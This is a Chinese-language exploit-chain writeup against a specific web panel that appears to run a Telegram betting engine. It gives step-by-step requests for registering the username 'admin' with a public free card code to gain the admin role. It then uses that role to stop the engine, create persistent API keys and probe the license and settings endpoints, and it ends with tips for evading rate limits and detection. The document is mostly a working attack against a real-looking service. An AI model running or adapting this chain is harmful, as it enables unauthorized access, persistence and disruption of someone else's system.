# 利用链（每请求间隔 ≥8s，直连源站 --resolve）
1. GET /  → Set-Cookie: tk=<静态平台口令>（全站共享，仅读+?k=）
2. POST /api/user {"action":"captcha"} → svg 里 <text>4位码</text> + id
3. POST /api/user {"action":"register","username":"admin","password":"Passw0rd!","card":"TGFT-2026-NBTG-NBTG-6666","captcha":"<码>","cid":"<id>"}
   → {"ok":true,"token":"<24B>","user":{"role":"admin"}}  ← 角色由用户名推导
   （card 即首页注册弹窗明文可复制的免费码；若该用户名已被注册过则返回 {"ok":false,"error":"账号已存在"}——该差分可作「admin 账号出自公开注册流程」的判据）
4. 带 Cookie: us=<token>; tk=<口令> 依次实测 admin 能力：
   POST /api/control {"action":"stop"} → {"ok":true,"state":"STOPPED"}   # 停引擎
   POST /api/control {"action":"start"} → need_steps[TG登录/投注群/策略] # 启动有三步业务前置
   POST /api/settings {"prefs":{"amount":{"per_bet":1}}} → ok
   GET  /api/settings（带us）per_bet=1；GET /api/settings（仅tk）仍=688888 → settings 按 uid 隔离，写不到运营者配置
   POST /api/user {"action":"key_create"} → {"key":"tg28_..."}           # 持久凭据(10个/用户)，Web端无调用点
   POST /api/algo_recalc → {"ok":true,"count":54}                        # admin 独占面板功能
   POST /api/license {"action":"local_activate","code":"TGFT-ZZZZ-ZZZZ-ZZZZ-ZZZZ"} → "卡密不存在" # 假码拒伪
5. 服务器权限面：35 个 /api/* 全为 JSON API、无 upload/import/backup，后端 Python http.server 无脚本解析面 → 无 webshell 落地路径，持久入口=账号+key。
# 对照组：同流程随机用户名注册返回 role=user。
# 反检测：单线程后端限速 ≥8s；HEAD→501 用 GET；连续快请求 502 非封禁，等待即恢复。